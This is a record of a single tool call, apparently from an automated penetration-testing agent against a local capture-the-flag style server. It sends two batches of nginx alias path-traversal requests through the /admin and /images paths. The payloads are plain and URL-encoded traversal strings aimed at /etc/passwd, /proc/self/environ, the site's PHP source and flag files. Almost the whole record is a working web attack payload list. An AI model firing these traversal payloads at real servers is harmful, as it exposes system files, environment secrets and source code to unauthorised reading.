# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"alias_traversal_admin","params":{"concurrent":7,"exclude-size":"5609,5622,5628,555,758,116,8979","fuzztag":true,"max-body-size":800,"max-requests":12,"packet":"GET {{params(p)}} HTTP/1.1\r\nHost: 127.0.0.1:33002\r\n\r\n","timeout":10,"variables":{"p":["/admin../etc/passwd","/admin..%2f..%2f..%2fetc%2fpasswd","/admin%2f..%2f..%2fetc%2fpasswd","/admin/..%2f..%2f..%2fetc%2fpasswd","/admin../index.php","/admin../var/www/html/index.php","/admin../flag","/admin../flag.txt","/admin../proc/self/environ","/admin../var/www/html/login.php","/admin../admin/index.php","/admin../../../etc/passwd"]}},"reason":"admin 目录 nginx alias 路径穿越读文件","tool_name":"do_http_request"},{"identifier":"alias_traversal_images","params":{"concurrent":6,"exclude-size":"5609,5622,5628,555,758,116,8979","fuzztag":true,"max-body-size":800,"max-requests":10,"packet":"GET {{params(p)}} HTTP/1.1\r\nHost: 127.0.0.1:33002\r\n\r\n","timeout":10,"variables":{"p":["/images../etc/passwd","/images..%2f..%2f..%2fetc%2fpasswd","/images%2f..%2f..%2fetc%2fpasswd","/images../index.php","/images../flag","/images../proc/self/environ","/images../var/www/html/login.php","/images../admin/index.php","/images../etc/hostname","/images../var/www/html/flag.php"]}},"reason":"images 目录 nginx alias 路径穿越读文件","tool_name":"do_http_request"}],"identifier":"nginx_alias_traversal_probe"}
```

